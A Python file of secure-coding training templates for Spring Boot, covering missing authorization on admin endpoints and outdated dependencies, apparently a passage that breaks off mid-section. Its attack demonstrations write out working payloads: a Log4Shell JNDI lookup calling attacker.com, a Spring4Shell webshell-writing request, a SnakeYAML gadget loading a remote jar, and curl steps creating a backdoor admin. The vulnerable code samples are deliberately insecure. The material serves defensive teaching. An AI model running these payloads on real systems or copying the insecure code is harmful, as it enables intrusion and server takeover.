#!/usr/bin/env python3
"""
Complete Spring Boot Security Code Templates - Part 2
Categories 3-8: Insecure Design through API Abuse

Author: Scott Thornton, perfecXion.ai
Date: February 5, 2026
"""

# =============================================================================
# CATEGORY 3: Insecure Design (Missing Authorization on Admin Endpoints)
# CVE: CVE-2023-20860 - Spring Security Authorization Bypass
# OWASP: A04:2021 - Insecure Design
# =============================================================================

INSECURE_DESIGN_VULNERABLE = '''## Vulnerable Implementation

```java
// VULNERABLE: Missing authorization on administrative endpoints
package com.example.admin;

import org.springframework.web.bind.annotation.*;
import org.springframework.http.ResponseEntity;
import java.util.List;
import java.util.Map;

@RestController
@RequestMapping("/api/admin")
public class AdminController {

    private final UserService userService;
    private final SystemConfigService configService;

    public AdminController(UserService userService,
                           SystemConfigService configService) {
        this.userService = userService;
        this.configService = configService;
    }

    @GetMapping("/users")
    public ResponseEntity<?> getAllUsers() {
        // VULNERABLE: No authorization check
        // Any authenticated user can access all user records
        List<User> users = userService.findAll();
        return ResponseEntity.ok(users);
    }

    @DeleteMapping("/users/{id}")
    public ResponseEntity<?> deleteUser(@PathVariable Long id) {
        // VULNERABLE: No role check - any user can delete accounts
        userService.delete(id);
        return ResponseEntity.ok("User deleted");
    }

    @PostMapping("/config/update")
    public ResponseEntity<?> updateSystemConfig(@RequestBody Map<String, String> config) {
        // VULNERABLE: No authorization - any user can modify system configuration
        configService.updateConfig(config);
        return ResponseEntity.ok("Configuration updated");
    }

    @GetMapping("/logs")
    public ResponseEntity<?> getSystemLogs(@RequestParam(defaultValue = "100") int lines) {
        // VULNERABLE: Exposes sensitive logs without authorization
        List<String> logs = readSystemLogs(lines);
        return ResponseEntity.ok(logs);
    }
}

@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                // VULNERABLE: All /api/** endpoints only require authentication
                // No role-based authorization - regular users can access admin functions
                .requestMatchers("/api/**").authenticated()
                .anyRequest().permitAll()
            )
            .formLogin(Customizer.withDefaults());

        return http.build();
    }
}
```

### Attack Demonstration

**Step 1: Regular user authenticates**
```bash
# Attacker creates normal user account
curl -X POST http://victim.com/api/register \
  -H "Content-Type: application/json" \
  -d '{"username":"attacker","password":"password123","email":"attacker@evil.com"}'

# Login and obtain session
curl -X POST http://victim.com/api/login \
  -c cookies.txt \
  -H "Content-Type: application/json" \
  -d '{"username":"attacker","password":"password123"}'
```

**Step 2: Access administrative functions without authorization**
```bash
# List all users (including admins with sensitive data)
curl -b cookies.txt http://victim.com/api/admin/users

# Response: Full user database including emails, roles, account status
# [{"id":1,"username":"admin","email":"admin@victim.com","role":"ADMIN"},
#  {"id":2,"username":"ceo","email":"ceo@victim.com","role":"USER"}, ...]

# Modify system configuration
curl -X POST -b cookies.txt http://victim.com/api/admin/config/update \
  -H "Content-Type: application/json" \
  -d '{"maintenance_mode":"true","debug_enabled":"true"}'

# Access system logs
curl -b cookies.txt "http://victim.com/api/admin/logs?lines=1000"

# Response: Full application logs including:
# - Database connection strings with passwords
# - API keys and secrets
# - User authentication attempts
# - Internal IP addresses
```

**Step 3: Privilege escalation and account takeover**
```bash
# Delete admin user accounts
curl -X DELETE -b cookies.txt http://victim.com/api/admin/users/1

# Create new admin account (if endpoint exists)
curl -X POST -b cookies.txt http://victim.com/api/admin/users/create \
  -H "Content-Type: application/json" \
  -d '{"username":"backdoor","password":"backdoor123","role":"ADMIN"}'
```

**Impact:**
- Unauthorized access to all user data
- Privilege escalation from regular user to admin
- System configuration manipulation
- Log access revealing secrets (DB passwords, API keys)
- Account deletion (denial of service)
- Complete application takeover
'''

INSECURE_DESIGN_SECURE = '''## Secure Implementation

### Tier 1: Critical Fix (5 min)

**Add @PreAuthorize annotations for role-based access control**

```java
// SECURE: Role-based authorization on admin endpoints
package com.example.admin;

import org.springframework.security.access.prepost.PreAuthorize;
import org.springframework.web.bind.annotation.*;
import org.springframework.http.ResponseEntity;
import java.util.List;
import java.util.Map;

@RestController
@RequestMapping("/api/admin")
@PreAuthorize("hasRole('ADMIN')")  // ✅ Require ADMIN role for entire controller
public class SecureAdminController {

    private final UserService userService;
    private final SystemConfigService configService;

    public SecureAdminController(UserService userService,
                                 SystemConfigService configService) {
        this.userService = userService;
        this.configService = configService;
    }

    @GetMapping("/users")
    @PreAuthorize("hasRole('ADMIN')")  // ✅ Explicit role check
    public ResponseEntity<?> getAllUsers() {
        List<User> users = userService.findAll();
        return ResponseEntity.ok(users);
    }

    @DeleteMapping("/users/{id}")
    @PreAuthorize("hasRole('ADMIN')")  // ✅ Only admins can delete
    public ResponseEntity<?> deleteUser(@PathVariable Long id) {
        userService.delete(id);
        return ResponseEntity.ok("User deleted");
    }

    @PostMapping("/config/update")
    @PreAuthorize("hasRole('ADMIN')")  // ✅ Protect configuration changes
    public ResponseEntity<?> updateSystemConfig(@RequestBody Map<String, String> config) {
        configService.updateConfig(config);
        return ResponseEntity.ok("Configuration updated");
    }
}

@Configuration
@EnableWebSecurity
@EnableMethodSecurity  // ✅ Enable @PreAuthorize annotations
public class SecureSecurityConfig {

    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                // ✅ Explicit path-based authorization
                .requestMatchers("/api/admin/**").hasRole("ADMIN")
                .requestMatchers("/api/user/**").hasAnyRole("USER", "ADMIN")
                .requestMatchers("/api/public/**").permitAll()
                .anyRequest().authenticated()
            )
            .formLogin(Customizer.withDefaults());

        return http.build();
    }
}
```

### Tier 2: Essential Defenses (15 min)

**Add fine-grained permissions and ownership checks**

```java
// SECURE: Fine-grained authorization with custom permissions
package com.example.admin;

import org.springframework.security.access.prepost.PreAuthorize;
import org.springframework.security.core.Authentication;
import org.springframework.web.bind.annotation.*;
import org.springframework.http.ResponseEntity;

@RestController
@RequestMapping("/api/admin")
public class FineGrainedAdminController {

    private final UserService userService;
    private final AuthorizationService authService;

    @GetMapping("/users")
    @PreAuthorize("hasAuthority('USER_READ_ALL')")  // ✅ Permission-based (not just role)
    public ResponseEntity<?> getAllUsers() {
        List<User> users = userService.findAll();
        return ResponseEntity.ok(users);
    }

    @DeleteMapping("/users/{id}")
    @PreAuthorize("hasAuthority('USER_DELETE') and @authService.canDeleteUser(#id)")
    public ResponseEntity<?> deleteUser(@PathVariable Long id, Authentication auth) {
        // ✅ Additional ownership check via SpEL expression
        // Prevents admins from deleting super-admin accounts

        if (!authService.canDeleteUser(id, auth)) {
            return ResponseEntity.status(403).body("Cannot delete this user");
        }

        userService.delete(id);
        return ResponseEntity.ok("User deleted");
    }

    @GetMapping("/users/{id}")
    @PreAuthorize("@authService.canAccessUser(#id, authentication)")
    public ResponseEntity<?> getUser(@PathVariable Long id, Authentication auth) {
        // ✅ Custom authorization logic
        // Users can view their own profile, admins can view all

        User user = userService.findById(id);
        return ResponseEntity.ok(user);
    }

    @PutMapping("/users/{id}/role")
    @PreAuthorize("hasAuthority('USER_MANAGE_ROLES') and @authService.canModifyUserRole(#id, #newRole)")
    public ResponseEntity<?> updateUserRole(
            @PathVariable Long id,
            @RequestBody String newRole,
            Authentication auth) {

        // ✅ Prevent privilege escalation
        // Admins cannot grant themselves SUPER_ADMIN role
        // SUPER_ADMIN role requires existing SUPER_ADMIN to assign

        if (!authService.canModifyUserRole(id, newRole, auth)) {
            return ResponseEntity.status(403).body("Insufficient privileges");
        }

        userService.updateRole(id, newRole);
        return ResponseEntity.ok("Role updated");
    }
}

// SECURE: Custom authorization service
@Service
public class AuthorizationService {

    private final UserService userService;

    public AuthorizationService(UserService userService) {
        this.userService = userService;
    }

    public boolean canAccessUser(Long userId, Authentication auth) {
        // ✅ Users can access their own profile
        Long currentUserId = getCurrentUserId(auth);
        if (userId.equals(currentUserId)) {
            return true;
        }

        // ✅ Admins can access all profiles
        return hasRole(auth, "ADMIN");
    }

    public boolean canDeleteUser(Long userId, Authentication auth) {
        // ✅ Cannot delete yourself
        Long currentUserId = getCurrentUserId(auth);
        if (userId.equals(currentUserId)) {
            return false;
        }

        // ✅ Cannot delete super-admin unless you are super-admin
        User targetUser = userService.findById(userId);
        if (hasRole(targetUser, "SUPER_ADMIN") && !hasRole(auth, "SUPER_ADMIN")) {
            return false;
        }

        return hasAuthority(auth, "USER_DELETE");
    }

    public boolean canModifyUserRole(Long userId, String newRole, Authentication auth) {
        // ✅ Prevent self-privilege-escalation
        Long currentUserId = getCurrentUserId(auth);
        if (userId.equals(currentUserId)) {
            return false;
        }

        // ✅ Only SUPER_ADMIN can grant SUPER_ADMIN role
        if (newRole.equals("SUPER_ADMIN") && !hasRole(auth, "SUPER_ADMIN")) {
            return false;
        }

        return hasAuthority(auth, "USER_MANAGE_ROLES");
    }

    private boolean hasRole(Authentication auth, String role) {
        return auth.getAuthorities().stream()
            .anyMatch(a -> a.getAuthority().equals("ROLE_" + role));
    }

    private boolean hasAuthority(Authentication auth, String authority) {
        return auth.getAuthorities().stream()
            .anyMatch(a -> a.getAuthority().equals(authority));
    }

    private Long getCurrentUserId(Authentication auth) {
        UserDetails userDetails = (UserDetails) auth.getPrincipal();
        return userService.findByUsername(userDetails.getUsername()).getId();
    }
}
```

### Tier 3: Production Hardening (30 min)

**Add audit logging, authorization monitoring, and testing**

```java
// SECURE: Complete authorization with audit trail
package com.example.security;

import org.springframework.security.access.AccessDeniedException;
import org.springframework.security.core.Authentication;
import org.springframework.security.core.context.SecurityContextHolder;
import org.springframework.stereotype.Component;
import org.aspectj.lang.JoinPoint;
import org.aspectj.lang.annotation.Aspect;
import org.aspectj.lang.annotation.Before;
import org.aspectj.lang.annotation.AfterThrowing;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import io.micrometer.core.instrument.Counter;
import io.micrometer.core.instrument.MeterRegistry;

@Aspect
@Component
public class AuthorizationAuditAspect {

    private static final Logger log = LoggerFactory.getLogger(AuthorizationAuditAspect.class);
    private final Counter authorizationDenied;
    private final Counter privilegedOperations;

    public AuthorizationAuditAspect(MeterRegistry registry) {
        this.authorizationDenied = Counter.builder("security.authorization.denied")
            .description("Authorization denied events")
            .register(registry);

        this.privilegedOperations = Counter.builder("security.authorization.privileged_ops")
            .description("Privileged operations executed")
            .register(registry);
    }

    // ✅ Log all admin operations
    @Before("@annotation(org.springframework.security.access.prepost.PreAuthorize) && within(com.example.admin..*)")
    public void logPrivilegedAccess(JoinPoint joinPoint) {
        Authentication auth = SecurityContextHolder.getContext().getAuthentication();

        if (auth != null) {
            String username = auth.getName();
            String method = joinPoint.getSignature().toShortString();
            Object[] args = joinPoint.getArgs();

            log.info("Privileged operation - User: {}, Method: {}, Arguments: {}",
                username, method, sanitizeArguments(args));

            privilegedOperations.increment();
        }
    }

    // ✅ Log authorization failures
    @AfterThrowing(
        pointcut = "@annotation(org.springframework.security.access.prepost.PreAuthorize)",
        throwing = "ex"
    )
    public void logAuthorizationFailure(JoinPoint joinPoint, AccessDeniedException ex) {
        Authentication auth = SecurityContextHolder.getContext().getAuthentication();

        if (auth != null) {
            String username = auth.getName();
            String method = joinPoint.getSignature().toShortString();

            log.warn("Authorization denied - User: {}, Method: {}, Reason: {}",
                username, method, ex.getMessage());

            authorizationDenied.increment();
        }
    }

    private String sanitizeArguments(Object[] args) {
        // ✅ Remove sensitive data from logs
        if (args == null || args.length == 0) {
            return "[]";
        }

        StringBuilder sb = new StringBuilder("[");
        for (int i = 0; i < args.length; i++) {
            if (i > 0) sb.append(", ");

            Object arg = args[i];
            if (arg == null) {
                sb.append("null");
            } else if (arg instanceof String) {
                String str = (String) arg;
                if (str.length() > 50) {
                    sb.append(str.substring(0, 50)).append("...");
                } else {
                    sb.append(str);
                }
            } else {
                sb.append(arg.getClass().getSimpleName());
            }
        }
        sb.append("]");
        return sb.toString();
    }
}

// SECURE: Authorization event publisher for SIEM integration
@Component
public class AuthorizationEventPublisher {

    private final ApplicationEventPublisher eventPublisher;

    public AuthorizationEventPublisher(ApplicationEventPublisher eventPublisher) {
        this.eventPublisher = eventPublisher;
    }

    public void publishAuthorizationDenied(String username, String resource, String action) {
        AuthorizationDeniedEvent event = new AuthorizationDeniedEvent(
            this,
            username,
            resource,
            action,
            Instant.now()
        );
        eventPublisher.publishEvent(event);
    }

    public void publishPrivilegeEscalation(String username, String targetUser, String operation) {
        PrivilegeEscalationAttemptEvent event = new PrivilegeEscalationAttemptEvent(
            this,
            username,
            targetUser,
            operation,
            Instant.now()
        );
        eventPublisher.publishEvent(event);
    }
}

// SECURE: Integration tests for authorization
@SpringBootTest
@AutoConfigureMockMvc
public class AuthorizationTest {

    @Autowired
    private MockMvc mockMvc;

    @Test
    @WithMockUser(username = "regularuser", roles = {"USER"})
    public void testRegularUserCannotAccessAdminEndpoints() throws Exception {
        // ✅ VERIFY: Regular users are denied access to admin functions
        mockMvc.perform(get("/api/admin/users"))
            .andExpect(status().isForbidden());
    }

    @Test
    @WithMockUser(username = "admin", roles = {"ADMIN"})
    public void testAdminCanAccessAdminEndpoints() throws Exception {
        // ✅ VERIFY: Admin users can access admin functions
        mockMvc.perform(get("/api/admin/users"))
            .andExpect(status().isOk());
    }

    @Test
    @WithMockUser(username = "admin", roles = {"ADMIN"})
    public void testAdminCannotDeleteSuperAdmin() throws Exception {
        // ✅ VERIFY: Regular admins cannot delete super-admin accounts
        mockMvc.perform(delete("/api/admin/users/1"))  // User 1 is SUPER_ADMIN
            .andExpect(status().isForbidden());
    }

    @Test
    @WithMockUser(username = "admin", roles = {"ADMIN"})
    public void testAdminCannotEscalateOwnPrivileges() throws Exception {
        // ✅ VERIFY: Self-privilege-escalation is prevented
        mockMvc.perform(put("/api/admin/users/2/role")  // User 2 is admin themselves
                .contentType("application/json")
                .content("\\"SUPER_ADMIN\\""))
            .andExpect(status().isForbidden());
    }

    @Test
    @WithMockUser(username = "user1", roles = {"USER"})
    public void testUserCanAccessOwnProfile() throws Exception {
        // ✅ VERIFY: Users can access their own resources
        mockMvc.perform(get("/api/users/profile"))
            .andExpect(status().isOk());
    }
}
```

**Incident Response Procedures:**

```markdown
## Authorization Bypass Detection and Response

### Detection Indicators
1. Regular users accessing /api/admin/** endpoints (403 responses in logs)
2. Users accessing resources they don't own (check resource IDs vs user ID)
3. Role changes without SUPER_ADMIN authorization
4. High volume of authorization denied events from single user
5. Admin operations outside business hours

### Immediate Actions
1. **Review access logs** - identify unauthorized access attempts
2. **Check for privilege escalation** - verify no unauthorized role changes
3. **Audit admin accounts** - ensure no rogue admin accounts created
4. **Review system configuration changes** - verify no unauthorized modifications

### Investigation Steps
1. Correlate authorization failures with user accounts
2. Check if any unauthorized operations succeeded (check audit logs)
3. Review code changes - ensure @PreAuthorize annotations present
4. Verify SecurityConfig properly restricts admin paths
5. Check for authentication bypass (access without credentials)

### Remediation
1. **Add @PreAuthorize annotations** to all admin endpoints
2. **Enable method security** in SecurityConfig
3. **Implement custom authorization service** for complex permission checks
4. **Add audit logging** for all privileged operations
5. **Require MFA** for administrative functions

### Post-Incident Hardening
1. Implement authorization monitoring/alerting
2. Add automated tests for authorization rules
3. Conduct authorization code review
4. Implement least privilege principle
5. Enable comprehensive audit logging for admin operations
```
'''

# =============================================================================
# CATEGORY 4: Vulnerable Components (Dependency CVEs)
# CVE: Multiple (Spring Boot dependency vulnerabilities)
# OWASP: A06:2021 - Vulnerable and Outdated Components
# =============================================================================

VULNERABLE_COMPONENTS_VULNERABLE = '''## Vulnerable Implementation

```xml
<!-- VULNERABLE: pom.xml with outdated dependencies containing known CVEs -->
<?xml version="1.0" encoding="UTF-8"?>
<project xmlns="http://maven.apache.org/POM/4.0.0"
         xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
         xsi:schemaLocation="http://maven.apache.org/POM/4.0.0
         http://maven.apache.org/xsd/maven-4.0.0.xsd">
    <modelVersion>4.0.0</modelVersion>

    <groupId>com.example</groupId>
    <artifactId>vulnerable-app</artifactId>
    <version>1.0.0</version>

    <parent>
        <groupId>org.springframework.boot</groupId>
        <artifactId>spring-boot-starter-parent</artifactId>
        <!-- VULNERABLE: Spring Boot 2.6.6 (April 2022) -->
        <!-- Contains CVE-2022-22965 (Spring4Shell) -->
        <!-- Contains CVE-2022-22950 (SpEL DoS) -->
        <version>2.6.6</version>
    </parent>

    <dependencies>
        <dependency>
            <groupId>org.springframework.boot</groupId>
            <artifactId>spring-boot-starter-web</artifactId>
        </dependency>

        <!-- VULNERABLE: Log4j 2.14.1 (pre-Log4Shell fix) -->
        <!-- CVE-2021-44228 (Log4Shell) - CVSS 10.0 CRITICAL -->
        <!-- CVE-2021-45046 (Bypass) - CVSS 9.0 CRITICAL -->
        <dependency>
            <groupId>org.apache.logging.log4j</groupId>
            <artifactId>log4j-core</artifactId>
            <version>2.14.1</version>
        </dependency>

        <!-- VULNERABLE: Jackson Databind 2.13.1 -->
        <!-- CVE-2022-42003 (Deep wrapper array RCE) -->
        <!-- CVE-2022-42004 (Resource exhaustion) -->
        <dependency>
            <groupId>com.fasterxml.jackson.core</groupId>
            <artifactId>jackson-databind</artifactId>
            <version>2.13.1</version>
        </dependency>

        <!-- VULNERABLE: Apache Commons Text 1.9 -->
        <!-- CVE-2022-42889 (Text4Shell) - String interpolation RCE -->
        <dependency>
            <groupId>org.apache.commons</groupId>
            <artifactId>commons-text</artifactId>
            <version>1.9</version>
        </dependency>

        <!-- VULNERABLE: Tomcat 9.0.60 (embedded in Spring Boot 2.6.6) -->
        <!-- CVE-2022-34305 (Request smuggling) -->

        <!-- VULNERABLE: SnakeYAML 1.30 -->
        <!-- CVE-2022-25857 (Unsafe deserialization DoS) -->
        <!-- CVE-2022-38749 (Code execution via Constructor) -->
        <dependency>
            <groupId>org.yaml</groupId>
            <artifactId>snakeyaml</artifactId>
            <version>1.30</version>
        </dependency>
    </dependencies>

    <build>
        <plugins>
            <plugin>
                <groupId>org.springframework.boot</groupId>
                <artifactId>spring-boot-maven-plugin</artifactId>
            </plugin>
        </plugins>
    </build>
</project>
```

### Attack Demonstration

**Step 1: Identify vulnerable dependencies**
```bash
# Attacker uses dependency scanning tools to identify CVEs
mvn dependency-check:check

# Or use Snyk/OWASP Dependency-Check
snyk test --all-projects

# Identifies:
# - Spring Boot 2.6.6 → CVE-2022-22965 (Spring4Shell)
# - Log4j 2.14.1 → CVE-2021-44228 (Log4Shell)
# - Jackson 2.13.1 → CVE-2022-42003
# - SnakeYAML 1.30 → CVE-2022-38749
```

**Step 2: Exploit Log4Shell (CVE-2021-44228)**
```bash
# Attacker injects JNDI lookup string in HTTP header
curl -H "X-Api-Version: \${jndi:ldap://attacker.com/Exploit}" \
  http://victim.com/api/endpoint

# Log4j processes header, performs JNDI lookup, loads malicious class
# Attacker gains RCE with application privileges
```

**Step 3: Exploit Spring4Shell (CVE-2022-22965)**
```bash
# Attacker modifies ClassLoader via parameter binding
curl "http://victim.com/api/endpoint?class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di" \
  -d "class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp" \
  -d "class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT" \
  -d "class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell" \
  -d "class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat="

# Writes JSP webshell to server
# Attacker executes arbitrary commands via webshell
```

**Step 4: Exploit SnakeYAML deserialization (CVE-2022-38749)**
```bash
# Attacker sends malicious YAML with Constructor gadget
curl -X POST http://victim.com/api/config/import \
  -H "Content-Type: application/x-yaml" \
  -d "!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL [\\"http://attacker.com/exploit.jar\\"]]]]"

# SnakeYAML deserializes malicious YAML, loads remote class
# Arbitrary code execution achieved
```

**Impact:**
- Multiple critical RCE vulnerabilities (Log4Shell, Spring4Shell, SnakeYAML)
- Complete server compromise
- Vulnerabilities easily exploitable with public PoCs
- Affects default Spring Boot configuration
- No authentication required for most exploits
'''

VULNERABLE_COMPONENTS_SECURE = '''## Secure Implementation

### Tier 1: Critical Fix (5 min)

**Update all dependencies to patched versions**

```xml
<!-- SECURE: pom.xml with current, patched dependencies -->
<?xml version="1.0" encoding="UTF-8"?>
<project xmlns="http://maven.apache.org/POM/4.0.0"
         xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
         xsi:schemaLocation="http://maven.apache.org/POM/4.0.0
         http://maven.apache.org/xsd/maven-4.0.0.xsd">
    <modelVersion>4.0.0</modelVersion>

    <groupId>com.example</groupId>
    <artifactId>secure-app</artifactId>
    <version>1.0.0</version>

    <parent>
        <groupId>org.springframework.boot</groupId>
        <artifactId>spring-boot-starter-parent</artifactId>
        <!-- ✅ SECURE: Spring Boot 3.2.2 (February 2024) -->
        <!-- Patches: Spring4Shell, SpEL DoS, and other CVEs -->
        <version>3.2.2</version>
    </parent>

    <properties>
        <java.version>17</java.version>
        <!-- ✅ Override dependency versions to patched releases -->
        <log4j2.version>2.20.0</log4j2.version>
        <jackson.version>2.15.3</jackson.version>
        <snakeyaml.version>2.2</snakeyaml.version>
    </properties>

    <dependencies>
        <dependency>
            <groupId>org.springframework.boot</groupId>
            <artifactId>spring-boot-starter-web</artifactId>
        </dependency>

        <!-- ✅ SECURE: Log4j 2.20.0 (patched Log4Shell + all subsequent CVEs) -->
        <dependency>
            <groupId>org.apache.logging.log4j</groupId>
            <artifactId>log4j-core</artifactId>
            <version>${log4j2.version}</version>
        </dependency>

        <!-- ✅ SECURE: Jackson 2.15.3 (patched all known gadgets) -->
        <dependency>
            <groupId>com.fasterxml.jackson.core</groupId>
            <artifactId>jackson-databind</artifactId>
            <version>${jackson.version}</version>
        </dependency>

        <!-- ✅ SECURE: Apache Commons Text 1.10.0 (Text4Shell patched) -->
        <dependency>
            <groupId>org.apache.commons</groupId>
            <artifactId>commons-text</artifactId>
            <version>1.10.0</version>
        </dependency>

        <!-- ✅ SECURE: SnakeYAML 2.2 (Constructor gadgets patched) -->
        <dependency>
            <groupId>org.yaml</groupId>
            <artifactId>snakeyaml</artifactId>
            <version>${snakeyaml.version}</version>
        </dependency>
    </dependencies>

    <build>
        <plugins>
            <plugin>
                <groupId>org.springframework.boot</groupId>
                <artifactId>spring-boot-maven-plugin</artifactId>
            </plugin>

            <!-- ✅ OWASP Dependency-Check Maven plugin -->
            <plugin>
                <groupId>org.owasp</groupId>
                <artifactId>dependency-check-maven</artifactId>
                <version>9.0.7</version>
                <configuration>
                    <failBuildOnCVSS>7</failBuildOnCVSS>  <!-- Fail on HIGH+ severity -->
                    <suppressionFile>dependency-check-suppressions.xml</suppressionFile>
                </configuration>
                <executions>
                    <execution>
                        <goals>
                            <goal>check</goal>
                        </goals>
                    </execution>
                </executions>
            </plugin>
        </plugins>
    </build>
</project>
```

### Tier 2: Essential Defenses (15 min)

**Add automated dependency scanning in CI/CD pipeline**

```yaml
# ✅ SECURE: GitHub Actions workflow for dependency scanning
# .github/workflows/security-scan.yml
name: Security Scan

on:
  push:
    branches: [ main ]
  pull_request:
    branches: [ main ]
  schedule:
    - cron: '0 0 * * 0'  # Weekly scan

jobs:
  dependency-scan:
    runs-on: ubuntu-latest

    steps:
      - uses: actions/checkout@v4

      - name: Set up JDK 17
        uses: actions/setup-java@v4
        with:
          java-version: '17'
          distribution: 'temurin'

      - name: Cache Maven packages
        uses: actions/cache@v3
        with:
          path: ~/.m2
          key: ${{ runner.os }}-m2-${{ hashFiles('**/pom.xml') }}

      # ✅ OWASP Dependency-Check scan
      - name: Run OWASP Dependency-Check
        run: mvn dependency-check:check

      # ✅ Snyk vulnerability scan
      - name: Run Snyk to check for vulnerabilities
        uses: snyk/actions/maven@master
        env:
          SNYK_TOKEN: ${{ secrets.SNYK_TOKEN }}
        with:
          args: --severity-threshold=high --fail-on=all

      # ✅ Upload scan results
      - name: Upload Dependency-Check report
        uses: actions/upload-artifact@v3
        if: always()
        with:
          name: dependency-check-report
          path: target/dependency-check-report.html

      # ✅ Fail build on critical/high vulnerabilities
      - name: Check scan results
        run: |
          if grep -q "CRITICAL\\|HIGH" target/dependency-check-report.html; then
            echo "Critical or High severity vulnerabilities detected"
            exit 1
          fi
```

```xml
<!-- ✅ Dependency-Check suppression file for known false positives -->
<!-- dependency-check-suppressions.xml -->
<?xml version="1.0" encoding="UTF-8"?>
<suppressions xmlns="https://jeremylong.github.io/DependencyCheck/dependency-suppression.1.3.xsd">

    <!-- Suppress false positives or accepted risks -->
    <suppress>
        <notes>False positive - this CVE doesn't affect our usage</notes>
        <packageUrl regex="true">^pkg:maven/org\.example/.*$</packageUrl>
        <cve>CVE-2023-12345</cve>
    </suppress>

</suppressions>
```

### Tier 3: Production Hardening (30 min)

**Implement comprehensive SCA with monitoring and alerting**

```java
// ✅ SECURE: Runtime dependency vulnerability monitoring
package com.example.security;

import org.springframework.boot.context.event.ApplicationReadyEvent;
import org.springframework.context.event.EventListener;
import org.springframework.stereotype.Component;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import io.micrometer.core.instrument.Gauge;
import io.micrometer.core.instrument.MeterRegistry;
import org.apache.maven.model.Model;
import org.apache.maven.model.io.xpp3.MavenXpp3Reader;
import java.io.FileReader;
import java.util.*;

@Component
public class DependencySecurityMonitor {

    private static final Logger log = LoggerFactory.getLogger(DependencySecurityMonitor.class);
    private final MeterRegistry registry;
    private int vulnerableDependencyCount = 0;

    // ✅ Known vulnerable versions (update regularly)
    private static final Map<String, Set<String>> VULNERABLE_VERSIONS = Map.of(
        "org.apache.logging.log4j:log4j-core", Set.of(
            "2.0", "2.1", "2.2", "2.3", "2.4", "2.5", "2.6", "2.7", "2.8",
            "2.9", "2.10", "2.11", "2.12", "2.13", "2.14", "2.15.0", "2.16.0"
        ),
        "org.springframework:spring-core", Set.of(
            "5.3.0", "5.3.1", "5.3.2", "5.3.3", "5.3.4", "5.3.5",
            "5.3.6", "5.3.7", "5.3.8", "5.3.9", "5.3.10", "5.3.11",
            "5.3.12", "5.3.13", "5.3.14", "5.3.15", "5.3.16", "5.3.17"
        ),
        "org.yaml:snakeyaml", Set.of(
            "1.0", "1.1", "1.2", "1.3", "1.4", "1.5", "1.6", "1.7", "1.8",
            "1.9", "1.10", "1.11", "1.12", "1.13", "1.14", "1.15", "1.16",
            "1.17", "1.18", "1.19", "1.20", "1.21", "1.22", "1.23", "1.24",
            "1.25", "1.26", "1.27", "1.28", "1.29", "1.30", "1.31", "1.32", "1.33"
        )
    );

    public DependencySecurityMonitor(MeterRegistry registry) {
        this.registry = registry;

        // ✅ Register metric for vulnerable dependencies
        Gauge.builder("security.vulnerable_dependencies", this, m -> m.vulnerableDependencyCount)
            .description("Number of dependencies with known CVEs")
            .register(registry);
    }

    @EventListener(ApplicationReadyEvent.class)
    public void checkDependenciesOnStartup() {
        log.info("Scanning application dependencies for known vulnerabilities...");

        try {
            // ✅ Parse pom.xml at runtime
            MavenXpp3Reader reader = new MavenXpp3Reader();
            Model model = reader.read(new FileReader("pom.xml"));

            List<String> vulnerableDeps = new ArrayList<>();

            model.getDependencies().forEach(dep -> {
                String artifact = dep.getGroupId() + ":" + dep.getArtifactId();
                String version = dep.getVersion();

                // Check against known vulnerable versions
                if (VULNERABLE_VERSIONS.containsKey(artifact)) {
                    Set<String> vulnVersions = VULNERABLE_VERSIONS.get(artifact);
                    if (vulnVersions.contains(version)) {
                        vulnerableDeps.add(artifact + ":" + version);
                        log.error("SECURITY ALERT: Vulnerable dependency detected - {}:{}",
                            artifact, version);
                    }
                }
            });

            vulnerableDependencyCount = vulnerableDeps.size();

            if (!vulnerableDeps.isEmpty()) {
                log.error("APPLICATION CONTAINS {} VULNERABLE DEPENDENCIES:", vulnerableDeps.size());
                vulnerableDeps.forEach(dep -> log.error("  - {}", dep));
                log.error("IMMEDIATE ACTION REQUIRED: Update dependencies to patched versions");

                // ✅ Optionally fail fast in production
                if (isProductionEnvironment() && vulnerableDependencyCount > 0) {
                    throw new IllegalStateException(
                        "Application startup aborted: vulnerable dependencies detected in production"
                    );
                }
            } else {
                log.info("Dependency scan complete - no known vulnerabilities detected");
            }

        } catch (Exception e) {
            log.error("Failed to scan dependencies", e);
        }
    }

    private boolean isProductionEnvironment() {
        String env = System.getenv("SPRING_PROFILES_ACTIVE");
        return env != null && env.contains("prod");
    }
}
```

```yaml
# ✅ Renovate configuration for automated dependency updates
# renovate.json
{
  "$schema": "https://docs.renovatebot.com/renovate-schema.json",
  "extends": [
    "config:base"
  ],
  "schedule": ["before 3am on Monday"],
  "dependencyDashboard": true,
  "labels": ["dependencies"],
  "packageRules": [
    {
      "matchUpdateTypes": ["major", "minor", "patch"],
      "matchCurrentVersion": "!/^0/",
      "automerge": false,
      "groupName": "all non-major dependencies",
      "groupSlug": "all-minor-patch"
    },
    {
      "matchDepTypes": ["dependencies"],
      "matchPackagePatterns": [
        "spring-boot",
        "spring-security",
        "log4j",
        "jackson",
        "snakeyaml"
      ],
      "labels": ["security", "dependencies"],
      "reviewers": ["security-team"],
      "prPriority": 10
    }
  ],
  "vulnerabilityAlerts": {
    "labels": ["security"],
    "assignees": ["@security-team"],
    "prPriority": 100
  }
}
```

**Incident Response Procedures:**

```markdown
## Vulnerable Dependency Incident Response

### Detection Indicators
1. Automated dependency scanner alerts (Snyk, OWASP Dependency-Check, Renovate)
2. CVE announcements for dependencies in use
3. Public exploits published for used library versions
4. Security researcher disclosure
5. Unusual application behavior (RCE, DoS, data exfiltration)

### Immediate Actions
1. **Identify affected systems** - which deployments use vulnerable version
2. **Check for exploitation** - review logs for attack patterns
3. **Assess criticality** - CVSS score, exploitability, public PoC availability
4. **Patch or mitigate** - update dependency or implement workaround

### Investigation Steps
